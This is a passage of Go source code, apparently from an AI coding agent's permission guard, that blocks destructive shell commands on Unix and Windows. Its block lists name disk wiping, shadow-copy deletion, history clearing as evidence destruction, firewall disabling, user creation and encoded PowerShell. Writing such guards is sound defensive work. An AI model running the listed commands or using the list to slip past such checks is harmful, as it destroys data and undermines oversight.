		// L3-15: rm -f / rm -rf 系统目录
		if strings.Contains(preview, "rm -f") || strings.Contains(preview, "rm -rf") ||
			strings.Contains(preview, "rm -r -f") || strings.Contains(preview, "rm -fr") {
			for _, dir := range systemDirs {
				if strings.Contains(preview, dir) {
					return newToolError("PERMISSION_DENIED",
						"检测到删除系统目录文件（%s），该操作不可逆，已拦截", dir)
				}
			}
		}
		// rm 系统关键文件
		for _, path := range systemCriticalPaths {
			if strings.Contains(preview, path) {
				return newToolError("PERMISSION_DENIED",
					"检测到删除系统关键文件（%s），该操作不可逆，已拦截", path)
			}
		}
	}

	// --- L3-16: chmod 777 敏感文件 ---
	if strings.Contains(preview, "chmod ") {
		if strings.Contains(preview, "777") || strings.Contains(preview, "a+rwx") ||
			strings.Contains(preview, "a+rw") || strings.Contains(preview, "a=rwx") {
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED",
						"检测到修改敏感文件权限为全局可读写（%s），已拦截", fragment)
				}
			}
			for _, path := range systemCriticalPaths {
				if strings.Contains(preview, path) {
					return newToolError("PERMISSION_DENIED",
						"检测到修改系统文件权限为全局可读写（%s），已拦截", path)
				}
			}
		}
	}

	// --- L3-17: chown 敏感文件 ---
	if strings.Contains(preview, "chown ") {
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED",
					"检测到修改敏感文件所有者（%s），已拦截", fragment)
			}
		}
		for _, path := range systemCriticalPaths {
			if strings.Contains(preview, path) {
				return newToolError("PERMISSION_DENIED",
					"检测到修改系统文件所有者（%s），已拦截", path)
			}
		}
	}

	// --- L3-18: 覆盖系统关键文件 ---
	// 检测 > 或 >> 重定向到系统关键文件
	for _, path := range systemCriticalPaths {
		if strings.Contains(preview, "> "+path) || strings.Contains(preview, ">"+path) ||
			strings.Contains(preview, ">> "+path) || strings.Contains(preview, ">>"+path) {
			return newToolError("PERMISSION_DENIED",
				"检测到覆盖系统关键文件（%s），已拦截", path)
		}
	}

	// --- L3-19: 磁盘覆写 ---
	// dd if= 已在 highRiskPatterns 中覆盖；这里补充 dd of=/dev/ 变体
	if strings.Contains(preview, "dd ") {
		if strings.Contains(preview, "of=/dev/") {
			return newToolError("PERMISSION_DENIED",
				"检测到磁盘覆写操作（dd of=/dev/...），该操作不可逆，已拦截")
		}
	}

	// --- L3-20: 终止关键系统进程 ---
	// kill -9 1（PID 1 为 init/systemd）
	if strings.Contains(preview, "kill ") {
		if strings.Contains(preview, "kill -9 1") || strings.Contains(preview, "kill -kill 1") ||
			strings.Contains(preview, "kill -9 -1") || strings.Contains(preview, "kill -kill -1") {
			return newToolError("PERMISSION_DENIED",
				"检测到终止关键系统进程（PID 1），已拦截")
		}
	}

	// L3-21: pkill -9（killall 已在 highRiskPatterns 中覆盖）
	if strings.Contains(preview, "pkill -9") {
		return newToolError("PERMISSION_DENIED",
			"检测到批量终止用户进程（pkill -9），已拦截")
	}

	// --- L3-22: 清空文件内容（证据销毁） ---
	// : > file, > file, cat /dev/null > file
	truncateIndicators := []string{": >", "cat /dev/null >"}
	for _, indicator := range truncateIndicators {
		if strings.Contains(preview, indicator) {
			for _, path := range historyPaths {
				if strings.Contains(preview, path) {
					return newToolError("PERMISSION_DENIED",
						"检测到清空文件内容（%s，疑似证据销毁），已拦截", path)
				}
			}
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED",
						"检测到清空敏感文件内容（%s，疑似证据销毁），已拦截", fragment)
				}
			}
		}
	}
	// > ~/.bash_history（无 : 前缀）
	if strings.Contains(preview, "> ~") || strings.Contains(preview, ">~") {
		for _, path := range historyPaths {
			if strings.Contains(preview, path) {
				return newToolError("PERMISSION_DENIED",
					"检测到清空文件内容（%s，疑似证据销毁），已拦截", path)
			}
		}
	}
	// truncate -s 0
	if strings.Contains(preview, "truncate ") {
		for _, path := range historyPaths {
			if strings.Contains(preview, path) {
				return newToolError("PERMISSION_DENIED",
					"检测到截断历史文件（%s，疑似证据销毁），已拦截", path)
			}
		}
	}

	// --- L3-23: 安全擦除文件 ---
	if strings.Contains(preview, "shred ") {
		return newToolError("PERMISSION_DENIED",
			"检测到安全擦除文件操作（shred），该操作不可逆，已拦截")
	}

	// --- L3-24: 卸载文件系统 ---
	if strings.Contains(preview, "umount ") || strings.Contains(preview, "diskutil unmount") {
		if strings.Contains(preview, "umount /") || strings.Contains(preview, "umount ~") ||
			strings.Contains(preview, "diskutil unmount") {
			return newToolError("PERMISSION_DENIED",
				"检测到卸载文件系统操作，已拦截")
		}
	}

	// --- L3-25: 关机/重启 ---
	// shutdown 和 reboot 已在 highRiskPatterns 中覆盖
	// 补充 halt、poweroff（仅匹配命令位置的词）、init 0/6
	if matched := matchCommandName(preview, "halt", "poweroff"); matched != "" {
		return newToolError("PERMISSION_DENIED",
			"检测到关机/重启操作（%s），已拦截", matched)
	}
	shutdownPatterns := []string{"init 0", "init 6"}
	for _, pattern := range shutdownPatterns {
		if strings.Contains(preview, pattern) {
			return newToolError("PERMISSION_DENIED",
				"检测到关机/重启操作（%s），已拦截", pattern)
		}
	}

	// --- 脚本语言内的破坏性操作 ---
	if err := guardScriptDestructiveActions(payload, preview); err != nil {
		return err
	}

	return nil
}

// guardScriptDestructiveActions 检测通过脚本语言（Python/Perl/Ruby/PHP/Node.js）
// 执行的破坏性操作。攻击者可绕过 rm/chmod 等命令级拦截，使用脚本语言的 API
// 实现同类操作，如 os.remove('/etc/passwd')、shutil.rmtree('/home/user') 等。
func guardScriptDestructiveActions(payload commandArguments, preview string) error {
	// 脚本语言执行关键词
	scriptIndicators := []string{
		"python ", "python3 ", "python2 ",
		"perl ", "perl -e",
		"ruby ", "ruby -e",
		"php ", "php -r",
		"node ", "node -e",
		"powershell ", "powershell.exe ",
		"pwsh ", "pwsh.exe ",
	}
	hasScript := false
	for _, s := range scriptIndicators {
		if strings.Contains(preview, s) {
			hasScript = true
			break
		}
	}
	if !hasScript {
		return nil
	}

	// 脚本语言中的破坏性文件操作 API
	destructiveAPIPatterns := []string{
		// Python 文件删除
		"os.remove", "os.unlink",
		// Python 目录递归删除
		"shutil.rmtree",
		// Python 权限修改
		"os.chmod",
		// Python 所有者修改
		"os.chown",
		// Python 通过 os.system/subprocess 执行 shell 命令
		"os.system", "subprocess.run", "subprocess.call", "subprocess.Popen",
		// Python pathlib 删除
		"path.unlink", "path.rmdir",
		// Node.js 文件操作
		"unlinksync", "rmsync", "rmdirsync",
		"chmodsync", "chownsync",
		// Ruby 文件操作
		"fileutils.rm_rf", "fileutils.rm",
		// PHP 文件操作
		"unlink(",
		// PowerShell 破坏性 Cmdlet（小写匹配）
		"remove-item", "clear-content", "set-content",
		"stop-process", "format-volume", "clear-disk",
		"remove-partition", "stop-computer", "restart-computer",
		"remove-itemproperty", "clear-item",
	}
	hasDestructiveAPI := false
	for _, p := range destructiveAPIPatterns {
		if strings.Contains(preview, p) {
			hasDestructiveAPI = true
			break
		}
	}
	if !hasDestructiveAPI {
		return nil
	}

	// 检查脚本中是否包含敏感路径
	for _, fragment := range sensitivePathFragmentsForGuard() {
		if containsSensitiveFragment(preview, fragment) {
			return newToolError("PERMISSION_DENIED",
				"检测到脚本语言执行破坏性操作访问敏感路径（%s），已拦截", fragment)
		}
	}

	// 检查脚本中是否包含系统关键路径
	systemCriticalPaths := []string{
		"/etc/", "/usr/", "/bin/", "/sbin/", "/boot/",
		"/dev/", "/sys/", "/proc/", "/lib/",
	}
	for _, path := range systemCriticalPaths {
		if strings.Contains(preview, path) {
			return newToolError("PERMISSION_DENIED",
				"检测到脚本语言执行破坏性操作系统路径（%s），已拦截", path)
		}
	}

	// 检查脚本中是否包含用户重要目录
	homeDirPatterns := []string{
		"~/documents", "~/desktop", "~/downloads",
		"/home/", "/users/",
	}
	for _, pattern := range homeDirPatterns {
		if strings.Contains(preview, pattern) {
			return newToolError("PERMISSION_DENIED",
				"检测到脚本语言执行破坏性操作访问用户目录（%s），已拦截", pattern)
		}
	}

	// shutil.rmtree 总是危险，即使目标不在敏感路径列表中
	if strings.Contains(preview, "shutil.rmtree") {
		return newToolError("PERMISSION_DENIED",
			"检测到脚本语言执行递归删除目录操作（shutil.rmtree），已拦截")
	}

	// os.system + rm 组合
	if strings.Contains(preview, "os.system") && strings.Contains(preview, "rm ") {
		return newToolError("PERMISSION_DENIED",
			"检测到脚本语言通过 os.system 执行删除操作，已拦截")
	}

	return nil
}

// windowsDrivePathPattern 返回所有可能的 Windows 盘符路径前缀（如 "c:\\" ~ "z:\\"）。
// 用于盘符无关的路径匹配，避免硬编码 C 盘导致遗漏安装在 D 盘或其他盘符的 Windows 系统。
// 仅作为环境变量不可用时的兜底方案。
func windowsDrivePathPattern(suffix string) []string {
	var result []string
	for c := byte('c'); c <= 'z'; c++ {
		result = append(result, string(c)+":\\"+suffix)
	}
	return result
}

// previewContainsAny 检查 preview 是否包含 patterns 中任一项。
func previewContainsAny(preview string, patterns []string) bool {
	for _, p := range patterns {
		if strings.Contains(preview, p) {
			return true
		}
	}
	return false
}

// windowsSystemRootPaths 返回 Windows 系统目录路径列表，优先从 SystemRoot 和 WINDIR
// 环境变量读取真实路径（如 "C:\\Windows"），回退到全盘符扫描作为兜底。
// 这样可以精确匹配当前系统真实的安装路径，而非盲猜所有盘符。
func windowsSystemRootPaths() []string {
	var paths []string
	seen := map[string]struct{}{}
	addPath := func(p string) {
		p = strings.ToLower(strings.TrimSpace(p))
		if p == "" {
			return
		}
		if _, ok := seen[p]; ok {
			return
		}
		seen[p] = struct{}{}
		paths = append(paths, p)
	}
	// 优先从环境变量读取真实路径
	addPath(os.Getenv("SystemRoot"))
	addPath(os.Getenv("WINDIR"))
	// 兜底：如果环境变量不可用（如非 Windows 平台测试场景），回退到全盘符扫描
	if len(paths) == 0 {
		paths = windowsDrivePathPattern("windows")
	}
	return paths
}

// windowsProgramFilesPaths 返回 Program Files 目录路径列表，优先从环境变量读取。
func windowsProgramFilesPaths() []string {
	var paths []string
	seen := map[string]struct{}{}
	addPath := func(p string) {
		p = strings.ToLower(strings.TrimSpace(p))
		if p == "" {
			return
		}
		if _, ok := seen[p]; ok {
			return
		}
		seen[p] = struct{}{}
		paths = append(paths, p)
	}
	addPath(os.Getenv("ProgramFiles"))
	addPath(os.Getenv("ProgramFiles(x86)"))
	addPath(os.Getenv("PROGRAMFILES"))
	// 兜底
	if len(paths) == 0 {
		paths = windowsDrivePathPattern("program files")
	}
	return paths
}

// windowsUserDirPaths 返回 Windows 用户目录路径列表，优先从环境变量读取。
// 覆盖 USERPROFILE、HOMEDRIVE+HOMEPATH 组合，以及全盘符 \users 兜底。
func windowsUserDirPaths() []string {
	var paths []string
	seen := map[string]struct{}{}
	addPath := func(p string) {
		p = strings.ToLower(strings.TrimSpace(p))
		if p == "" {
			return
		}
		if _, ok := seen[p]; ok {
			return
		}
		seen[p] = struct{}{}
		paths = append(paths, p)
	}
	addPath(os.Getenv("USERPROFILE"))
	// HOMEDRIVE + HOMEPATH 组合（如 C: + \Users\user）
	homeDrive := os.Getenv("HOMEDRIVE")
	homePath := os.Getenv("HOMEPATH")
	if homeDrive != "" && homePath != "" {
		addPath(strings.ToLower(homeDrive + homePath))
		// 同时添加 \users 前缀，用于匹配 rmdir /s \\users 场景
		addPath(strings.ToLower(homeDrive + "\\users"))
	}
	// 兜底
	if len(paths) == 0 {
		paths = windowsDrivePathPattern("users")
	}
	return paths
}

// guardWindowsDestructiveActions 检测 Windows 平台特有的破坏性操作。
// 覆盖范围：
//   - CMD 命令：del/erase, rmdir/rd /s, format, diskpart, taskkill /f,
//     sc delete, reg delete, bcdedit, vssadmin delete, cipher /w,
//     mountvol /d, icacls /grant, takeown /r, fsutil, sdelete, wmic,
//     netsh firewall, net user /add
//   - PowerShell Cmdlet：Remove-Item, Clear-Content, Set-Content,
//     Stop-Process, Format-Volume, Clear-Disk, Remove-Partition,
//     Stop-Computer, Restart-Computer, Set-ExecutionPolicy,
//     Remove-ItemProperty, Clear-Item
//   - PowerShell 反向 Shell（TCPClient）已在 guardReverseShell 中覆盖
//   - PowerShell -enc Base64 编码命令绕过
//
// formatDiskPattern 匹配磁盘格式化命令：format 后跟单个盘符加冒号（a-z 或 A-Z）。
// 例如 "format c:"、"format D:"。不匹配 "format /fs"、"format -w" 等，
// 以免误伤 npm run format、gofmt -w 等开发命令。
var formatDiskPattern = regexp.MustCompile(`(?i)\bformat\s+[a-z]:`)

// 该检测在 auto 审批模式下生效。
func guardWindowsDestructiveActions(payload commandArguments, preview string) error {
	// --- CMD 破坏性命令 ---

	// del / erase 删除文件
	if strings.Contains(preview, "del ") || strings.Contains(preview, "erase ") {
		// 检查是否删除敏感路径
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED",
					"检测到删除敏感文件（%s），该操作不可逆，已拦截", fragment)
			}
		}
		// del /f /q 强制删除系统目录
		if strings.Contains(preview, "del /f") || strings.Contains(preview, "del /q") ||
			strings.Contains(preview, "del /s") || strings.Contains(preview, "del /a") {
			windowsSysDirs := []string{
				"system32", "windows", "boot", "programdata",
				"\\windows\\",
			}
			windowsSysDirs = append(windowsSysDirs, windowsSystemRootPaths()...)
			for _, dir := range windowsSysDirs {
				if strings.Contains(preview, dir) {
					return newToolError("PERMISSION_DENIED",
						"检测到删除 Windows 系统目录文件（%s），已拦截", dir)
				}
			}
		}
	}

	// rmdir / rd /s /q 递归删除目录
	if strings.Contains(preview, "rmdir ") || strings.Contains(preview, "rd /") {
		if strings.Contains(preview, "/s") || strings.Contains(preview, "-s") {
			// 递归删除，检查敏感路径
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED",
						"检测到递归删除敏感目录（%s），已拦截", fragment)
				}
			}
			// 递归删除用户目录或系统目录
			windowsUserDirs := []string{
				"\\users\\", "\\desktop", "\\documents", "\\downloads",
				"\\pictures", "\\music", "\\videos",
				"%userprofile%",
			}
			windowsUserDirs = append(windowsUserDirs, windowsUserDirPaths()...)
			for _, dir := range windowsUserDirs {
				if strings.Contains(preview, dir) {
					return newToolError("PERMISSION_DENIED",
						"检测到递归删除用户目录（%s），已拦截", dir)
				}
			}
			windowsSysDirs := []string{
				"system32", "\\windows\\", "bootmgr",
			}
			windowsSysDirs = append(windowsSysDirs, windowsSystemRootPaths()...)
			for _, dir := range windowsSysDirs {
				if strings.Contains(preview, dir) {
					return newToolError("PERMISSION_DENIED",
						"检测到递归删除系统目录（%s），已拦截", dir)
				}
			}
		}
	}

	// format 格式化磁盘
	// 仅精确匹配 "format <盘符>:"（如 format c: / format d:），这是磁盘格式化的真实特征。
	// 不再使用宽松的 "format " 子串匹配，避免误伤 npm run format、gofmt -w、
	// ruff format、black --format 等常见开发命令。
	if formatDiskPattern.MatchString(preview) {
		return newToolError("PERMISSION_DENIED",
			"检测到格式化磁盘操作（format），该操作不可逆，已拦截")
	}

	// diskpart 磁盘分区操作
	if strings.Contains(preview, "diskpart ") {
		return newToolError("PERMISSION_DENIED",
			"检测到磁盘分区操作（diskpart），该操作不可逆，已拦截")
	}

	// taskkill /f 强制终止进程
	if strings.Contains(preview, "taskkill ") {
		if strings.Contains(preview, "/f") || strings.Contains(preview, "-f") {
			// taskkill /f /pid 1 终止关键系统进程
			if strings.Contains(preview, "/pid 1") || strings.Contains(preview, "-pid 1") ||
				strings.Contains(preview, "/im ") || strings.Contains(preview, "-im ") {
				return newToolError("PERMISSION_DENIED",
					"检测到强制终止进程操作（taskkill /f），已拦截")
			}
		}
	}

	// sc delete 删除系统服务
	if strings.Contains(preview, "sc delete") || strings.Contains(preview, "sc config") {
		return newToolError("PERMISSION_DENIED",
			"检测到修改/删除系统服务（sc），已拦截")
	}

	// reg delete 删除注册表项
	if strings.Contains(preview, "reg delete") {
		return newToolError("PERMISSION_DENIED",
			"检测到删除注册表项操作（reg delete），已拦截")
	}

	// bcdedit 修改启动配置
	if strings.Contains(preview, "bcdedit ") {
		return newToolError("PERMISSION_DENIED",
			"检测到修改启动配置（bcdedit），已拦截")
	}

	// vssadmin delete shadows 删除卷影副本
	if strings.Contains(preview, "vssadmin delete") {
		return newToolError("PERMISSION_DENIED",
			"检测到删除卷影副本（vssadmin delete shadows），已拦截")
	}

	// cipher /w 擦除空闲空间
	if strings.Contains(preview, "cipher ") {
		if strings.Contains(preview, "/w:") || strings.Contains(preview, "/w ") {
			return newToolError("PERMISSION_DENIED",
				"检测到擦除空闲空间操作（cipher /w），已拦截")
		}
	}

	// mountvol /d 卸载卷
	if strings.Contains(preview, "mountvol ") {
		if strings.Contains(preview, "/d") || strings.Contains(preview, "/n") {
			return newToolError("PERMISSION_DENIED",
				"检测到卸载卷操作（mountvol），已拦截")
		}
	}

	// icacls /grant 修改权限
	if strings.Contains(preview, "icacls ") {
		if strings.Contains(preview, "/grant") || strings.Contains(preview, "/deny") ||
			strings.Contains(preview, "/remove") || strings.Contains(preview, "/reset") {
			// 检查是否修改系统目录权限
			windowsSysPaths := []string{
				"system32", "\\windows\\",
				"\\program files\\",
			}
			windowsSysPaths = append(windowsSysPaths, windowsSystemRootPaths()...)
			windowsSysPaths = append(windowsSysPaths, windowsProgramFilesPaths()...)
			for _, path := range windowsSysPaths {
				if strings.Contains(preview, path) {
					return newToolError("PERMISSION_DENIED",
						"检测到修改系统目录权限（icacls %s），已拦截", path)
				}
			}
			// 检查是否授予 Everyone 完全控制
			if strings.Contains(preview, "everyone") && strings.Contains(preview, ":f") {
				return newToolError("PERMISSION_DENIED",
					"检测到授予 Everyone 完全控制权限（icacls），已拦截")
			}
		}
	}

	// takeown /r 递归夺取所有权
	if strings.Contains(preview, "takeown ") {
		if strings.Contains(preview, "/r") || strings.Contains(preview, "/d") {
			windowsSysPaths := []string{
				"system32", "\\windows\\",
				"\\program files\\",
			}
			windowsSysPaths = append(windowsSysPaths, windowsSystemRootPaths()...)
			windowsSysPaths = append(windowsSysPaths, windowsProgramFilesPaths()...)
			for _, path := range windowsSysPaths {
				if strings.Contains(preview, path) {
					return newToolError("PERMISSION_DENIED",
						"检测到夺取系统目录所有权（takeown %s），已拦截", path)
				}
			}
		}
	}

	// fsutil 文件系统操作
	if strings.Contains(preview, "fsutil ") {
		if strings.Contains(preview, "createnew") || strings.Contains(preview, "truncate") ||
			strings.Contains(preview, "zero") || strings.Contains(preview, "setzerosdata") {
			return newToolError("PERMISSION_DENIED",
				"检测到文件系统破坏性操作（fsutil），已拦截")
		}
	}

	// sdelete 安全擦除
	if strings.Contains(preview, "sdelete ") {
		return newToolError("PERMISSION_DENIED",
			"检测到安全擦除文件操作（sdelete），该操作不可逆，已拦截")
	}

	// wmic process call terminate / service delete
	if strings.Contains(preview, "wmic ") {
		if strings.Contains(preview, "call terminate") || strings.Contains(preview, "service delete") ||
			strings.Contains(preview, "process delete") {
			return newToolError("PERMISSION_DENIED",
				"检测到通过 wmic 终止进程或删除服务，已拦截")
		}
	}

	// netsh firewall 禁用防火墙
	if strings.Contains(preview, "netsh ") {
		if strings.Contains(preview, "firewall set opmode disable") ||
			strings.Contains(preview, "advfirewall set allprofiles state off") ||
			strings.Contains(preview, "set opmode mode=disable") {
			return newToolError("PERMISSION_DENIED",
				"检测到禁用防火墙操作（netsh），已拦截")
		}
	}

	// net user /add 添加用户
	if strings.Contains(preview, "net user ") {
		if strings.Contains(preview, "/add") {
			return newToolError("PERMISSION_DENIED",
				"检测到添加用户操作（net user /add），已拦截")
		}
	}

	// --- PowerShell 破坏性 Cmdlet ---

	// Remove-Item（别名 ri/rm/del/rd/erase）递归强制删除
	if strings.Contains(preview, "remove-item") {
		if strings.Contains(preview, "-recurse") || strings.Contains(preview, "-force") ||
			strings.Contains(preview, "-r ") || strings.Contains(preview, "-f ") {
			// 检查敏感路径
			for _, fragment := range sensitivePathFragmentsForGuard() {
				if containsSensitiveFragment(preview, fragment) {
					return newToolError("PERMISSION_DENIED",
						"检测到 PowerShell 递归删除敏感路径（%s），已拦截", fragment)
				}
			}
			// 检查系统目录
			windowsSysPaths := []string{
				"system32", "\\windows\\",
				"\\users\\",
			}
			windowsSysPaths = append(windowsSysPaths, windowsSystemRootPaths()...)
			windowsSysPaths = append(windowsSysPaths, windowsUserDirPaths()...)
			for _, path := range windowsSysPaths {
				if strings.Contains(preview, path) {
					return newToolError("PERMISSION_DENIED",
						"检测到 PowerShell 递归删除系统路径（%s），已拦截", path)
				}
			}
		}
	}

	// Clear-Content 清空文件内容
	if strings.Contains(preview, "clear-content") || strings.Contains(preview, "clc ") {
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED",
					"检测到 PowerShell 清空敏感文件内容（%s），已拦截", fragment)
			}
		}
	}

	// Set-Content 覆盖文件内容
	if strings.Contains(preview, "set-content") {
		for _, fragment := range sensitivePathFragmentsForGuard() {
			if containsSensitiveFragment(preview, fragment) {
				return newToolError("PERMISSION_DENIED",
					"检测到 PowerShell 覆盖敏感文件内容（%s），已拦截", fragment)
			}
		}
	}

	// Stop-Process 终止进程
	if strings.Contains(preview, "stop-process") || strings.Contains(preview, "spps ") {
		if strings.Contains(preview, "-id 1") || strings.Contains(preview, "-id  1") ||
			strings.Contains(preview, "-force") {
			return newToolError("PERMISSION_DENIED",
				"检测到 PowerShell 终止进程操作（Stop-Process），已拦截")
		}
	}

	// Format-Volume 格式化卷
	if strings.Contains(preview, "format-volume") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 格式化卷操作（Format-Volume），已拦截")
	}

	// Clear-Disk 清除磁盘
	if strings.Contains(preview, "clear-disk") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 清除磁盘操作（Clear-Disk），已拦截")
	}

	// Remove-Partition 删除分区
	if strings.Contains(preview, "remove-partition") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 删除分区操作（Remove-Partition），已拦截")
	}

	// Stop-Computer 关机
	if strings.Contains(preview, "stop-computer") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 关机操作（Stop-Computer），已拦截")
	}

	// Restart-Computer 重启
	if strings.Contains(preview, "restart-computer") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 重启操作（Restart-Computer），已拦截")
	}

	// Set-ExecutionPolicy 修改执行策略
	if strings.Contains(preview, "set-executionpolicy") {
		if strings.Contains(preview, "bypass") || strings.Contains(preview, "unrestricted") {
			return newToolError("PERMISSION_DENIED",
				"检测到 PowerShell 降低执行策略（Set-ExecutionPolicy），已拦截")
		}
	}

	// Remove-ItemProperty 删除注册表属性
	if strings.Contains(preview, "remove-itemproperty") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 删除注册表属性（Remove-ItemProperty），已拦截")
	}

	// Clear-Item 清除注册表值
	if strings.Contains(preview, "clear-item") {
		return newToolError("PERMISSION_DENIED",
			"检测到 PowerShell 清除注册表值（Clear-Item），已拦截")
	}

	// PowerShell -enc Base64 编码命令（绕过检测）
	if strings.Contains(preview, "powershell ") || strings.Contains(preview, "pwsh ") {
		if strings.Contains(preview, "-enc ") || strings.Contains(preview, "-encodedcommand ") {
			return newToolError("PERMISSION_DENIED",
				"检测到 PowerShell Base64 编码命令（-enc），可能用于绕过检测，已拦截")
		}
	}

	return nil
}

func evaluatePermissionAction(config internalconfig.Config, toolName string, commandPreview string) (string, bool) {
	normalizedTool := strings.ToLower(strings.TrimSpace(toolName))
	normalizedCommand := strings.ToLower(strings.TrimSpace(commandPreview))
	for _, rule := range config.PermissionRules {
		if tool := strings.ToLower(strings.TrimSpace(rule.ToolName)); tool != "" && tool == normalizedTool {
			return runtimePermissionAction(rule.Action), true
		}
		if prefix := strings.ToLower(strings.TrimSpace(rule.CommandPrefix)); prefix != "" && strings.HasPrefix(normalizedCommand, prefix) {
			return runtimePermissionAction(rule.Action), true
		}
	}
	return "", false
}

func runtimePermissionAction(value string) string {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "allow", "ask", "deny":
		return strings.ToLower(strings.TrimSpace(value))
	default:
		return "deny"
	}
}

func isHiddenPath(path string) bool {
	for _, part := range strings.Split(filepath.ToSlash(path), "/") {
		if strings.HasPrefix(part, ".") && part != "." && part != ".." {
			return true
		}
	}
	return false
}

func shouldSkipDir(name string, excludeDirs []string) bool {
	for _, dir := range excludeDirs {
		if strings.EqualFold(name, dir) {
			return true
		}
	}
	return false
}
